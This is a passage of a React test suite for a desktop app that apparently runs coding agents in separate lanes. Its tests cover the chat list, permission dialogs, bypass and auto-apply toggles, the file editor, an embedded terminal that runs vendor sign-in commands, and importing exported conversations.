    expect(api.continueRun).toHaveBeenCalledExactlyOnceWith('r1', 1);
  });

  it('shows the message of a budget the cockpit refused', async () => {
    const cost = { usd: 0.2, tokens: { inputTokens: 1000, outputTokens: 0, cachedReadTokens: 0 }, uncounted: [] };
    const { api } = await restored([], [run('r1', { state: 'awaiting-budget', cost, maxUsd: 0.15 })]);
    api.continueRun.mockRejectedValueOnce(new Error("Error invoking remote method 'cockpit:continueRun': Error: the new budget must be above what the run has spent so far ($0.20)"));
    fireEvent.click(within(screen.getByRole('navigation', { name: 'Chats' })).getByRole('button', { name: /^task of r1/ }));
    fireEvent.click(screen.getByRole('button', { name: 'Continue' }));
    expect((await findAlert()).textContent).toBe('the new budget must be above what the run has spent so far ($0.20)');
  });

  it('Add agent opens the add-agent window with no workspace open, loads the registry through the api, and closes again', async () => {
    const { api } = fakeApi();
    render(<App api={api} />);
    await screen.findByRole('button', { name: 'Open folder' });
    fireEvent.click(screen.getByRole('button', { name: 'Add agent' }));
    expect(screen.getByRole('dialog', { name: 'Add an agent' })).toBeTruthy();
    expect(api.registryAgents).not.toHaveBeenCalled();

    fireEvent.click(screen.getByRole('button', { name: 'Load the ACP registry' }));
    await act(async () => {});
    expect(api.registryAgents).toHaveBeenCalledOnce();

    fireEvent.click(screen.getByRole('button', { name: 'Close' }));
    expect(screen.queryByRole('dialog', { name: 'Add an agent' })).toBeNull();
  });

  it('Add agent is in the cockpit too, and a permission request is drawn above its window, so a lane that asks is never hidden', async () => {
    const { api, emit } = fakeApi([lane('a1')]);
    await openWorkspace(api);
    fireEvent.click(screen.getByRole('button', { name: 'Add agent' }));
    const setup = screen.getByRole('dialog', { name: 'Add an agent' });

    await emit(lane('a1', { state: 'awaiting-permission', pendingPermission: asks }));
    const asking = await screen.findByRole('alertdialog');
    expect(setup.compareDocumentPosition(asking) & Node.DOCUMENT_POSITION_FOLLOWING).toBeTruthy(); // later in the page, so on top
  });
});

describe('the window laid out like Codex', () => {
  const changes: FileChange[] = [{ path: 'hello.txt', status: 'A', patch: '+++ b/hello.txt\n@@ -0,0 +1 @@\n+hello\n' }];
  const press = (code: string, extra: Partial<KeyboardEventInit> = {}) => fireEvent.keyDown(window, { code, metaKey: true, ...extra });

  it('has the keys of a new lane, a new run and the sidebar', async () => {
    const { api } = fakeApi([lane('a1')]);
    await openWorkspace(api);

    press('KeyN');
    expect(screen.getByLabelText('Task')).toBeTruthy();
    press('KeyN', { shiftKey: true });
    expect(screen.getByLabelText('Run id')).toBeTruthy();
    expect(screen.queryByLabelText('Task', { selector: '.start-lane textarea' })).toBeNull();

    press('KeyB');
    expect(screen.queryByRole('navigation', { name: 'Chats' })).toBeNull();
    press('KeyB');
    expect(screen.getByRole('navigation', { name: 'Chats' })).toBeTruthy();
  });

  it('leaves its keys alone while a question of an agent waits for the person', async () => {
    const { api } = fakeApi([lane('a1', { state: 'awaiting-permission', pendingPermission: asks })]);
    await openWorkspace(api);
    press('KeyB');
    expect(screen.getByRole('navigation', { name: 'Chats' })).toBeTruthy(); // the sidebar stayed
  });

  it('shows the workspace, what runs and waits, and the branch of the lane on screen in the status bar', async () => {
    const { api } = fakeApi([lane('a1', { state: 'running' }), lane('b2', { state: 'awaiting-permission', pendingPermission: asks })]);
    const list = await openWorkspace(api);
    const status = screen.getByRole('contentinfo');

    expect(status.textContent).toContain('/work/repo');
    expect(status.textContent).toContain('1 running');
    expect(status.textContent).toContain('1 waiting');
    expect(status.textContent).not.toContain('cockpit/a1');
    fireEvent.click(within(list).getByRole('button', { name: /^task of a1/ }));
    expect(status.textContent).toContain('cockpit/a1');
  });

  it('turns bypass on for every agent with one button, and shows that it is on', async () => {
    const { api } = fakeApi();
    await openWorkspace(api);
    const bypass = screen.getByRole('button', { name: 'Bypass' });
    expect(bypass.getAttribute('aria-pressed')).toBe('false');

    fireEvent.click(bypass);

    await waitFor(() => expect(bypass.getAttribute('aria-pressed')).toBe('true'));
    expect(api.setSettings).toHaveBeenCalledExactlyOnceWith({ bypass: true });
  });

  it('lands every finished chat by itself once auto-apply is turned on', async () => {
    const { api } = fakeApi();
    await openWorkspace(api);
    const auto = screen.getByRole('button', { name: 'Auto-apply' });

    fireEvent.click(auto);

    await waitFor(() => expect(auto.getAttribute('aria-pressed')).toBe('true'));
    expect(api.setSettings).toHaveBeenCalledExactlyOnceWith({ autoApply: true });
  });

  it('queues what is typed into a chat, and lists the tasks that wait for a place', async () => {
    const { api, emit, emitQueue } = fakeApi([lane('a1', { state: 'running' })]);
    await openWorkspace(api);
    fireEvent.click(await screen.findByRole('button', { name: /a1/ }));
    fireEvent.change(screen.getByRole('textbox', { name: 'Follow-up' }), { target: { value: 'then tests' } });
    fireEvent.click(screen.getByRole('button', { name: 'Send' }));
    expect(api.send).toHaveBeenCalledExactlyOnceWith('then tests', 'a1');

    emitQueue([{ id: 'm1', text: 'then tests', lane: 'a1' }, { id: 'm2', text: 'build the parser' }]);
    emit(lane('a1', { state: 'running' }));
    const waiting = screen.getByRole('region', { name: 'Waiting' });
    expect(within(waiting).getByText('build the parser')).toBeTruthy();
    fireEvent.click(within(waiting).getByRole('button', { name: 'Remove “build the parser” from the queue' }));
    expect(api.unqueue).toHaveBeenCalledExactlyOnceWith('m2');
  });

  it('opens the chat of a task sent from the new-chat box as soon as it has one', async () => {
    // the same words were sent once before: that chat is not the one awaited
    const before = run('q1', { prompt: 'add a readme', state: 'review', steps: [{ kind: 'write', lane: 'q1-1', agent: 'fake', startedAt: 0 }] });
    const fake = fakeApi([lane('q1-1', { prompt: 'add a readme' })], [before]);
    await openWorkspace(fake.api);

    sendTask('add a readme');
    expect(screen.queryByRole('region', { name: /^Lane/ })).toBeNull(); // nothing to open yet
    started(fake, 'q2', 'add a readme');

    expect(screen.getByRole('region', { name: 'Lane q2-1' })).toBeTruthy();
    const box = screen.getByRole('textbox', { name: 'Follow-up' }) as HTMLTextAreaElement;
    expect(document.activeElement).toBe(box); // the next message can be typed at once

    // a stronger agent taking the task over leaves what is being typed
    fireEvent.change(box, { target: { value: 'and a licence' } });
    const at = Date.now();
    fake.emitRun(run('q2', { prompt: 'add a readme', startedAt: at, steps: ['q2-1', 'q2-1b'].map((id) => ({ kind: 'write' as const, lane: id, agent: 'fake', startedAt: at })) }));
    fake.emit(lane('q2-1b', { state: 'running', prompt: 'add a readme' }));
    expect(screen.getByRole('region', { name: 'Lane q2-1b' })).toBeTruthy();
    expect((screen.getByRole('textbox', { name: 'Follow-up' }) as HTMLTextAreaElement).value).toBe('and a licence');
  });

  it('leaves the person where they went, and with the next task they are typing', async () => {
    const fake = fakeApi([lane('a1')]);
    const list = await openWorkspace(fake.api);

    sendTask('one');
    fireEvent.click(within(list).getByRole('button', { name: /^task of a1/ }));
    started(fake, 'q1', 'one');
    expect(screen.getByRole('region', { name: 'Lane a1' })).toBeTruthy();

    fireEvent.click(screen.getByRole('button', { name: 'New chat' }));
    sendTask('two');
    fireEvent.change(screen.getByLabelText('Task'), { target: { value: 'three, not sent' } });
    started(fake, 'q2', 'two');
    expect((screen.getByLabelText('Task') as HTMLTextAreaElement).value).toBe('three, not sent');
  });

  it('leaves the keyboard with a permission dialog when a chat opens under it', async () => {
    const fake = fakeApi();
    await openWorkspace(fake.api);

    sendTask('add a readme');
    fake.emit(lane('a1', { state: 'awaiting-permission', pendingPermission: asks }));
    started(fake, 'q1', 'add a readme');

    expect(screen.getByRole('region', { name: 'Lane q1-1' })).toBeTruthy();
    expect(screen.getByRole('alertdialog').contains(document.activeElement)).toBe(true);
  });

  it('opens the page of a task that failed before it had a chat', async () => {
    const { api, emitRun } = fakeApi();
    await openWorkspace(api);

    sendTask('add a readme');
    emitRun(run('q1', { prompt: 'add a readme', state: 'failed', error: 'no space left', startedAt: Date.now() }));

    expect(screen.getByRole('region', { name: 'Run q1' })).toBeTruthy();
  });

  it('keeps the changes of the lane on screen in a side panel that the button and the key hide and show', async () => {
    const { api } = fakeApi([lane('a1', { state: 'review' })]);
    api.review.mockResolvedValue(changes);
    const list = await openWorkspace(api);
    fireEvent.click(within(list).getByRole('button', { name: /^task of a1/ }));

    const panel = await screen.findByRole('complementary', { name: 'Changes' });
    expect(within(panel).getByRole('list', { name: 'Changed files' })).toBeTruthy();
    const toggle = screen.getByRole('button', { name: 'Changes 1' });
    expect(toggle.getAttribute('aria-pressed')).toBe('true');

    fireEvent.click(toggle);
    expect(screen.queryByRole('complementary', { name: 'Changes' })).toBeNull();
    press('KeyB', { altKey: true });
    expect(screen.getByRole('complementary', { name: 'Changes' })).toBeTruthy();
  });

  it('offers the next free lane id, puts the cursor in the task and starts on Enter', async () => {
    const { api } = fakeApi([lane('a1')]);
    await openWorkspace(api);
    fireEvent.click(screen.getByRole('button', { name: 'New chat' }));

    const task = screen.getByLabelText('Task');
    expect(document.activeElement).toBe(task);
    fireEvent.change(task, { target: { value: 'add a readme' } });
    fireEvent.keyDown(task, { key: 'Enter', shiftKey: true });
    expect(api.send).not.toHaveBeenCalled(); // a new line, not a send
    fireEvent.keyDown(task, { key: 'Enter' });
    expect(api.send).toHaveBeenCalledExactlyOnceWith('add a readme'); // auto, the default
    fireEvent.change(screen.getByLabelText('Agent'), { target: { value: 'claude' } });
    expect((screen.getByLabelText('Lane id') as HTMLInputElement).value).toBe('a2');
  });
});

// jsdom lays nothing out, and CodeMirror measures its text after it draws it.
Range.prototype.getClientRects = () => Object.assign([], { item: () => null }) as unknown as DOMRectList;

describe('the files and the editor', () => {
  const tree: TreeEntry[] = [{ path: 'a.txt' }, { path: 'b.txt', change: 'M' }];
  const read = { text: 'one\n', sha: 'sha-0', truncated: false };

  /** The CodeMirror view of the file on screen; it lives in the shadow root of its host. */
  function view(): EditorView {
    const dom = document.querySelector('.editor:not([hidden]) .code-host')?.shadowRoot?.querySelector<HTMLElement>('.cm-editor');
    const found = dom === undefined || dom === null ? null : EditorView.findFromDOM(dom);
    if (found === null) throw new Error('no editor on screen');
    return found;
  }
  const type = (insert: string) => act(() => view().dispatch({ changes: { from: 0, insert } }));
  const save = () => fireEvent.keyDown(window, { code: 'KeyS', metaKey: true });
  const tab = () => screen.getByRole('tab', { name: /a\.txt/ });

  /** Opens the workspace and the file a.txt in the editor. */
  async function openFile(api: CockpitApi, laneId?: string) {
    const list = await openWorkspace(api);
    if (laneId !== undefined) fireEvent.click(within(list).getByRole('button', { name: new RegExp(`^task of ${laneId}`) }));
    fireEvent.click(screen.getByRole('button', { name: 'Explorer' }));
    fireEvent.click(await screen.findByRole('button', { name: /^a\.txt/ }));
    await waitFor(() => expect(view().state.sliceDoc()).toBe('one\n'));
  }

  it('lists the files of the repository, and of the lane on screen', async () => {
    const { api } = fakeApi([lane('a1')]);
    api.tree.mockResolvedValue(tree);
    const list = await openWorkspace(api);

    fireEvent.click(screen.getByRole('button', { name: 'Explorer' }));
    expect(await screen.findByRole('button', { name: /^a\.txt/ })).toBeTruthy();
    expect(api.tree).toHaveBeenLastCalledWith(undefined);
    fireEvent.click(screen.getByRole('button', { name: 'Chats' }));
    fireEvent.click(within(screen.getByRole('navigation', { name: 'Chats' })).getByRole('button', { name: /^task of a1/ }));
    fireEvent.keyDown(window, { code: 'KeyE', metaKey: true, shiftKey: true });
    await waitFor(() => expect(api.tree).toHaveBeenLastCalledWith('a1'));
    expect(list).toBeTruthy();
  });

  it('opens a file in a tab and saves an edit on Cmd+S over the content it read', async () => {
    const { api } = fakeApi();
    api.tree.mockResolvedValue(tree);
    api.readFile.mockResolvedValue(read);
    await openFile(api);
    expect(api.readFile).toHaveBeenCalledExactlyOnceWith(undefined, 'a.txt');
    expect(tab().textContent).not.toContain('●');

    type('zero ');
    expect(tab().textContent).toContain('●');
    save();
    await waitFor(() => expect(tab().textContent).not.toContain('●'));
    expect(api.writeFile).toHaveBeenCalledExactlyOnceWith(undefined, 'a.txt', 'zero one\n', 'sha-0');
    expect(screen.getByLabelText('Task')).toBeTruthy(); // the chat stays beside the open file
  });

  it('reads the changes and the tree again after a save into a lane', async () => {
    const { api } = fakeApi([lane('a1')]);
    api.tree.mockResolvedValue(tree);
    api.readFile.mockResolvedValue(read);
    await openFile(api, 'a1');
    const [reviews, trees] = [api.review.mock.calls.length, api.tree.mock.calls.length];

    type('zero ');
    save();
    await waitFor(() => expect(api.review.mock.calls.length).toBeGreaterThan(reviews));
    expect(api.tree.mock.calls.length).toBeGreaterThan(trees);
  });

  it('is read-only, and says why, while the agent works in the lane', async () => {
    const { api } = fakeApi([lane('a1', { state: 'running' })]);
    api.tree.mockResolvedValue(tree);
    api.readFile.mockResolvedValue(read);
    await openFile(api, 'a1');

    expect(screen.getByText(/read-only until it is done/)).toBeTruthy();
    expect(view().state.readOnly).toBe(true);
    save();
    expect(api.writeFile).not.toHaveBeenCalled();
  });

  it('offers to reload or to overwrite when the file changed on disk', async () => {
    const { api } = fakeApi();
    api.tree.mockResolvedValue(tree);
    api.readFile.mockResolvedValue(read);
    api.writeFile.mockRejectedValueOnce(new Error("Error invoking remote method 'cockpit:writeFile': Error: a.txt changed on disk since it was read"));
    await openFile(api);
    type('zero ');
    save();

    expect((await findAlert()).textContent).toContain('changed on disk');
    api.readFile.mockResolvedValue({ text: 'theirs\n', sha: 'sha-9', truncated: false });
    fireEvent.click(screen.getByRole('button', { name: 'Overwrite' }));
    await waitFor(() => expect(api.writeFile).toHaveBeenLastCalledWith(undefined, 'a.txt', 'zero one\n', 'sha-9'));

    api.writeFile.mockRejectedValueOnce(new Error('a.txt changed on disk since it was read'));
    type('mine ');
    save();
    fireEvent.click(await screen.findByRole('button', { name: 'Reload' }));
    await waitFor(() => expect(view().state.sliceDoc()).toBe('theirs\n'));
    expect(shownAlert()).toBeUndefined();
  });

  it('asks before it closes a file with unsaved changes', async () => {
    const { api } = fakeApi();
    api.tree.mockResolvedValue(tree);
    api.readFile.mockResolvedValue(read);
    await openFile(api);
    type('zero ');

    fireEvent.click(screen.getByRole('button', { name: 'Close a.txt' }));
    fireEvent.click(screen.getByRole('button', { name: 'Discard changes' }));
    expect(screen.queryByRole('tab', { name: /a\.txt/ })).toBeNull();
    expect(api.writeFile).not.toHaveBeenCalled();
  });
});

describe('the terminal', () => {
  const ctrlBacktick = () => fireEvent.keyDown(window, { code: 'Backquote', ctrlKey: true });

  it('opens in the lane on screen, shows what the shell prints and sends what is typed', async () => {
    const { api, emitTerminal } = fakeApi([lane('a1')]);
    const list = await openWorkspace(api);
    fireEvent.click(within(list).getByRole('button', { name: /^task of a1/ }));

    ctrlBacktick();
    expect(await screen.findByRole('region', { name: 'Terminal' })).toBeTruthy();
    expect(api.openTerminal).toHaveBeenCalledExactlyOnceWith('a1', expect.objectContaining({ cols: expect.any(Number) }));
    await waitFor(() => expect(screenOf.typed.length).toBeGreaterThan(0));
    emitTerminal({ id: 't1', data: 'login: ' });
    expect(screenOf.written).toContain('login: ');
    screenOf.typed.at(-1)?.('ls\n');
    expect(api.writeTerminal).toHaveBeenLastCalledWith('t1', 'ls\n');

    ctrlBacktick();
    expect(screen.queryByRole('region', { name: 'Terminal' })).toBeNull();
    ctrlBacktick();
    expect(api.openTerminal).toHaveBeenCalledOnce(); // the same shell comes back
  });

  it('is a shell at home before a workspace is open', async () => {
    const { api } = fakeApi();
    render(<App api={api} />);
    fireEvent.click(screen.getByRole('button', { name: 'Terminal' }));
    await waitFor(() => expect(api.openTerminal).toHaveBeenCalledExactlyOnceWith(undefined, expect.anything()));
  });

  it('says when the shell ended and can start a new one', async () => {
    const { api, emitTerminal } = fakeApi();
    await openWorkspace(api);
    fireEvent.click(screen.getByRole('button', { name: 'Terminal' }));
    await waitFor(() => expect(screenOf.typed.length).toBeGreaterThan(0));
    emitTerminal({ id: 't1', exit: 1 });
    expect(screen.getByText('ended with 1')).toBeTruthy();
    fireEvent.click(screen.getByRole('button', { name: 'New shell' }));
    await waitFor(() => expect(api.openTerminal).toHaveBeenCalledTimes(2));
  });
});

describe('the accounts window', () => {
  const account = (label: string) => {
    fireEvent.click(screen.getByRole('button', { name: 'Accounts' }));
    fireEvent.click(within(screen.getByRole('dialog', { name: 'Accounts' })).getByRole('button', { name: label }));
  };

  it("runs the vendor's own sign-in once the shell prints: one click, nothing to type", async () => {
    const { api, emitTerminal } = fakeApi();
    await openWorkspace(api);
    account('Sign in to ChatGPT');
    expect(screen.queryByRole('dialog', { name: 'Accounts' })).toBeNull();
    expect(screen.getByRole('region', { name: 'Terminal' })).toBeTruthy();
    await act(async () => {}); // the shell is there, but has not printed anything yet
    expect(api.writeTerminal).not.toHaveBeenCalled();
    emitTerminal({ id: 't1', data: '% ' });
    emitTerminal({ id: 't1', data: 'more' });
    expect(api.writeTerminal).toHaveBeenCalledExactlyOnceWith('t1', '\x15npx -y @openai/codex login\r'); // Ctrl+U first, then Enter
  });

  it('types into the shell on screen, focuses it, and asks Codex for a device code on a server', async () => {
    const { api, emitTerminal } = fakeApi();
    render(<App api={api} />);
    connect('host', '/srv/repo');
    await screen.findByRole('navigation', { name: 'Chats' });
    fireEvent.click(screen.getByRole('button', { name: 'Terminal' }));
    await act(async () => {});
    emitTerminal({ id: 't1', data: '$ ' });
    const focused = screenOf.focused;
    account('Sign in to ChatGPT');
    expect(api.writeTerminal).toHaveBeenLastCalledWith('t1', '\x15npx -y @openai/codex login --device-auth\r');
    expect(screenOf.focused).toBeGreaterThan(focused);
    expect(api.openTerminal).toHaveBeenCalledOnce();
  });

  it('shows what is signed in, and looks again when asked and when the window comes back', async () => {
    const { api } = fakeApi();
    api.accounts.mockResolvedValue({
      accounts: [
        { id: 'claude', state: 'ready', agents: ['claude-fast', 'claude'] },
        { id: 'codex', state: 'signed-out', agents: [] },
        { id: 'antigravity', state: 'missing', agents: [] },
      ],
    });
    await openWorkspace(api);
    fireEvent.click(screen.getByRole('button', { name: 'Accounts' }));
    const dialog = screen.getByRole('dialog', { name: 'Accounts' });
    await within(dialog).findByText('✓ Ready: claude-fast, claude');
    expect(within(dialog).getByText('Not signed in')).toBeTruthy();
    expect(within(dialog).getByText('Not installed')).toBeTruthy();

    fireEvent.click(within(dialog).getByRole('button', { name: 'Check again' }));
    fireEvent.focus(window); // back from the browser the sign-in opened
    await waitFor(() => expect(api.accounts).toHaveBeenCalledTimes(3));
  });

  it('says when no agent is signed in, until one is', async () => {
    const { api } = fakeApi();
    const config = { gate: 'true', base: 'main', agents: [], detected: true as const, fingerprint: 'fp' };
    api.open.mockResolvedValue({ trusted: true, config });
    await openWorkspace(api);
    const hint = screen.getByRole('status', { name: 'No agent' });
    api.accounts.mockResolvedValue({ accounts: [], config: { ...config, agents: [{ name: 'claude', command: 'node', args: [], env: [], envPass: [] }] } });
    fireEvent.click(within(hint).getByRole('button', { name: 'Sign in' }));
    await waitFor(() => expect(screen.queryByRole('status', { name: 'No agent' })).toBeNull());
  });

  it('is there before a workspace is open, to sign in to GitHub and clone first', async () => {
    const { api, emitTerminal } = fakeApi();
    render(<App api={api} />);
    account('Clone a repository');
    await waitFor(() => expect(api.openTerminal).toHaveBeenCalledExactlyOnceWith(undefined, expect.anything()));
    emitTerminal({ id: 't1', data: '% ' });
    expect(api.writeTerminal).toHaveBeenLastCalledWith('t1', '\x15cd ~ && gh repo clone ');
  });
});

describe('a lane worked by hand', () => {
  it('is opened with no agent and no task, shows its terminal, and takes no follow-up prompts', async () => {
    const { api, emit } = fakeApi();
    await openWorkspace(api);
    fireEvent.click(screen.getByRole('button', { name: 'New chat' }));
    fireEvent.change(screen.getByLabelText('Agent'), { target: { value: '' } });
    fireEvent.change(screen.getByLabelText('Lane id'), { target: { value: 'h1' } });
    fireEvent.click(screen.getByRole('button', { name: 'Start' }));
    expect(api.openLane).toHaveBeenCalledExactlyOnceWith({ id: 'h1', task: '', claims: [] });
    expect(api.startLane).not.toHaveBeenCalled();

    emit({ ...lane('h1'), agent: undefined, prompt: '', log: [] });
    expect(await screen.findByRole('region', { name: 'Terminal' })).toBeTruthy();
    expect(api.openTerminal).toHaveBeenCalledExactlyOnceWith('h1', expect.anything());
    const thread = screen.getByRole('region', { name: 'Lane h1' });
    expect(within(thread).getByText('by hand')).toBeTruthy();
    expect(screen.queryByLabelText('Follow-up')).toBeNull();
  });

  it('reads its changes again when asked, since nothing tells the window about work in a terminal', async () => {
    const { api } = fakeApi([{ ...lane('h1'), agent: undefined, prompt: '', log: [] }]);
    const list = await openWorkspace(api);
    fireEvent.click(within(list).getByRole('button', { name: /^h1/ }));
    await waitFor(() => expect(api.review).toHaveBeenCalledOnce());
    fireEvent.click(await screen.findByRole('button', { name: 'Refresh' }));
    await waitFor(() => expect(api.review).toHaveBeenCalledTimes(2));
  });
});

describe('a message on auto', () => {
  it('goes to the queue, and the box is clear for the next one', async () => {
    const { api } = fakeApi();
    await openWorkspace(api);
    fireEvent.click(screen.getByRole('button', { name: 'New chat' }));
    expect(screen.queryByLabelText('Claims')).toBeNull(); // the queue's tasks take none, and name their lanes themselves
    expect(screen.queryByLabelText('Lane id')).toBeNull();
    const task = screen.getByLabelText('Task') as HTMLTextAreaElement;
    fireEvent.change(task, { target: { value: 'fix the typo' } });
    fireEvent.keyDown(task, { key: 'Enter' });
    fireEvent.change(task, { target: { value: 'then the tests' } });
    fireEvent.keyDown(task, { key: 'Enter' });

    expect(api.send.mock.calls).toEqual([['fix the typo'], ['then the tests']]);
    expect(task.value).toBe('');
    expect(api.startRun).not.toHaveBeenCalled();
    expect(api.startLane).not.toHaveBeenCalled();
  });

  it('suggests a lane id no run has taken', async () => {
    const { api } = fakeApi([], [run('a1')]);
    await openWorkspace(api);
    fireEvent.click(screen.getByRole('button', { name: 'New chat' }));
    fireEvent.change(screen.getByLabelText('Agent'), { target: { value: 'claude' } });
    expect((screen.getByLabelText('Lane id') as HTMLInputElement).value).toBe('a2');
  });

  it('is answered in one chat: that of whoever is writing now, with the run’s own failure', async () => {
    const write = (lane: string) => ({ kind: 'write' as const, lane, agent: lane.endsWith('b') ? 'strong' : 'weak', startedAt: 0 });
    const quick = (patch: Partial<RunView>) => run('q1', { prompt: 'fix it', ...patch });
    const { api, emit, emitRun } = fakeApi([lane('q1-1', { prompt: 'fix it' })], [quick({ steps: [write('q1-1')] })]);
    api.workspace.mockResolvedValueOnce({ workspace: '/work/repo', config: CONFIG });
    render(<App api={api} />);
    const list = await screen.findByRole('navigation', { name: 'Chats' });
    expect(within(list).getAllByRole('listitem')).toHaveLength(1);
    fireEvent.click(within(list).getByRole('button', { name: /^fix it/ }));
    expect(screen.getByRole('region', { name: 'Lane q1-1' })).toBeTruthy();

    // the check failed and a stronger agent took over: the chat goes on where the work does
    emit(lane('q1-1b', { agent: 'strong', prompt: 'fix it\n\nAn earlier attempt by weak failed the gate.' }));
    emitRun(quick({ steps: [write('q1-1'), write('q1-1b')] }));
    expect(screen.getByRole('region', { name: 'Lane q1-1b' })).toBeTruthy();
    expect(within(list).getAllByRole('listitem')).toHaveLength(1);
    // what the person sent stays what they sent; who works on it now is said beside it
    expect(within(screen.getByRole('log')).getByText('fix it')).toBeTruthy();
    expect(screen.queryByText(/earlier attempt/)).toBeNull();
    expect(screen.getByText('strong took over from weak.')).toBeTruthy();
    // the attempt that gave way is a sub-chat: folded away until the arrow is clicked, and shown itself when picked
    fireEvent.click(within(list).getByRole('button', { name: 'Sub-chats of fix it' }));
    fireEvent.click(within(list).getByRole('button', { name: /Earlier attempt/ }));
    expect(screen.getByRole('region', { name: 'Lane q1-1' })).toBeTruthy();
    fireEvent.click(within(list).getByRole('button', { name: /^fix it/ }));
    expect(screen.getByRole('region', { name: 'Lane q1-1b' })).toBeTruthy();

    emitRun(quick({ state: 'failed', error: 'no agent could do it', steps: [write('q1-1'), write('q1-1b')] }));
    expect(screen.getByText('no agent could do it')).toBeTruthy();
  });

  it('is still one chat after a restart, when only the attempts’ lanes are left', async () => {
    const { api } = fakeApi([lane('q1-1', { prompt: 'fix it' }), lane('q1-1b', { prompt: 'fix it' }), lane('q2-1', { prompt: 'then the docs' })]);
    const list = await openWorkspace(api);
    expect(within(list).getAllByRole('listitem').map((row) => row.textContent)).toEqual(['then the docs', 'fix it']);
    fireEvent.click(within(list).getByRole('button', { name: /^fix it/ }));
    expect(screen.getByRole('region', { name: 'Lane q1-1b' })).toBeTruthy();
    expect(within(list).getByRole('button', { name: /^fix it/ }).getAttribute('aria-current')).toBe('true');

    fireEvent.click(screen.getByRole('button', { name: 'New chat' }));
    expect(list.querySelector('[aria-current]')).toBeNull(); // the new chat is not the one that was open
  });
});

describe('the first screen', () => {
  const box = () => screen.findByLabelText('What should we build?') as Promise<HTMLTextAreaElement>;

  it('is a chat line: a message with no project gets one made for it, and its chat opens', async () => {
    const fake = fakeApi();
    const { api } = fake;
    render(<App api={api} />);
    const line = await box();
    fireEvent.change(line, { target: { value: 'make a blog' } });
    fireEvent.keyDown(line, { key: 'Enter' });

    await waitFor(() => expect(api.send).toHaveBeenCalledExactlyOnceWith('make a blog'));
    expect(api.newProject).toHaveBeenCalledExactlyOnceWith('make a blog');
    expect(api.open).toHaveBeenCalledExactlyOnceWith('/home/me/agent-ide-projects/blog', 'fp-new');

    started(fake, 'q1', 'make a blog');
    expect(screen.getByRole('region', { name: 'Lane q1-1' })).toBeTruthy();
  });

  it('sends the message to the project picked, once the person has trusted it', async () => {
    const { api } = fakeApi();
    api.recent.mockResolvedValue(['/repo/a', '/repo/b']);
    api.open.mockResolvedValueOnce({ trusted: false, config: CONFIG });
    render(<App api={api} />);
    const project = (await screen.findByLabelText('Project')) as HTMLSelectElement;
    await waitFor(() => expect(project.value).toBe('/repo/a'));
    fireEvent.change(project, { target: { value: '/repo/b' } });
    fireEvent.change(await box(), { target: { value: 'fix it' } });
    fireEvent.click(screen.getByRole('button', { name: 'Send' }));
    expect(await screen.findByRole('button', { name: /trust/i })).toBeTruthy();
    expect(api.send).not.toHaveBeenCalled();
    fireEvent.click(screen.getByRole('button', { name: /trust/i }));

    await waitFor(() => expect(api.send).toHaveBeenCalledExactlyOnceWith('fix it'));
    expect(api.open).toHaveBeenLastCalledWith('/repo/b', 'fp-1');
  });

  it('keeps what was typed when a folder is opened another way, and sends nothing', async () => {
    const { api } = fakeApi();
    api.recent.mockResolvedValue(['/repo/a']);
    render(<App api={api} />);
    fireEvent.change(await box(), { target: { value: 'half a thought' } });
    fireEvent.click(within(await screen.findByRole('region', { name: 'Recent' })).getByRole('button'));

    expect(((await screen.findByLabelText('Task')) as HTMLTextAreaElement).value).toBe('half a thought');
    expect(api.send).not.toHaveBeenCalled();
  });

  it('adds the text of a file to the message', async () => {
    const { api } = fakeApi();
    render(<App api={api} />);
    const line = await box();
    fireEvent.change(screen.getByLabelText('Add a file'), { target: { files: [new File(['use postgres'], 'spec.md')] } });
    await waitFor(() => expect(line.value).toContain('From the file spec.md:\nuse postgres'));
    fireEvent.change(screen.getByLabelText('Add a file'), { target: { files: [new File(['a\u0000b'], 'photo.bin')] } });
    expect((await findAlert()).textContent).toContain('photo.bin is not a text file');
  });
});

describe('continuing a chat', () => {
  it('lists the chats of the chosen agent, starts the lane on the picked one, and shows the task after the history', async () => {
    const { api, emit } = fakeApi();
    await openWorkspace(api);
    fireEvent.click(screen.getByRole('button', { name: 'New chat' }));
    expect(screen.queryByRole('button', { name: "Show this agent's chats" })).toBeNull(); // on auto there is no one agent
    fireEvent.change(screen.getByLabelText('Agent'), { target: { value: 'claude' } });
    fireEvent.click(screen.getByRole('button', { name: "Show this agent's chats" }));
    expect(api.chats).toHaveBeenCalledExactlyOnceWith('claude');

    fireEvent.change(await screen.findByLabelText('Chat'), { target: { value: 'c-1' } });
    fireEvent.change(screen.getByLabelText('Task'), { target: { value: 'go on' } });
    fireEvent.click(screen.getByRole('button', { name: 'Start' }));
    expect(api.startLane).toHaveBeenCalledExactlyOnceWith({ id: 'a1', agent: 'claude', prompt: 'go on', claims: [], chat: 'c-1' });

    emit({ ...lane('a1'), resumed: true, prompt: 'go on', log: [{ type: 'message', kind: 'user', text: 'fix the parser' }, { type: 'message', kind: 'user', text: 'go on' }] });
    const transcript = await screen.findByRole('log', { name: 'Agent transcript' });
    expect([...transcript.querySelectorAll('.user-message')].map((entry) => entry.textContent)).toEqual(['fix the parser', 'go on']);
  });

  it('says why the chats cannot be listed', async () => {
    const { api } = fakeApi();
    api.chats.mockRejectedValueOnce(new Error('agent claude does not list its chats'));
    await openWorkspace(api);
    fireEvent.click(screen.getByRole('button', { name: 'New chat' }));
    fireEvent.change(screen.getByLabelText('Agent'), { target: { value: 'claude' } });
    fireEvent.click(screen.getByRole('button', { name: "Show this agent's chats" }));
    expect(await screen.findByText('agent claude does not list its chats')).toBeTruthy();
  });
});

// jsdom's File has no text(); Chromium's does
File.prototype.text = function (this: File) {
  return new Promise<string>((resolve) => {
    const reader = new FileReader();
    reader.onload = () => resolve(reader.result as string);
    reader.readAsText(this);
  });
};

describe('a chat from an app', () => {
  const EXPORT = JSON.stringify([{ name: 'Docs', updated_at: '2026-12-02T10:00:00Z', chat_messages: [{ sender: 'human', text: 'write docs' }, { sender: 'assistant', text: 'done' }] }]);
  const pick = async (text: string) => {
    fireEvent.change(screen.getByLabelText('conversations.json'), { target: { files: [new File([text], 'conversations.json')] } });
    await act(async () => {});
  };

  it('is read from the export on this machine and added after the task, which still has to be written', async () => {
    const { api } = fakeApi();
    await openWorkspace(api);
    fireEvent.click(screen.getByRole('button', { name: 'New chat' }));
    await pick(EXPORT);
    fireEvent.change(await screen.findByLabelText('Conversation'), { target: { value: '0' } });
    const task = screen.getByLabelText('Task') as HTMLTextAreaElement;
    expect(task.value).toContain('an earlier conversation in Claude ("Docs")');
    expect((screen.getByRole('button', { name: 'Start' }) as HTMLButtonElement).disabled).toBe(true);
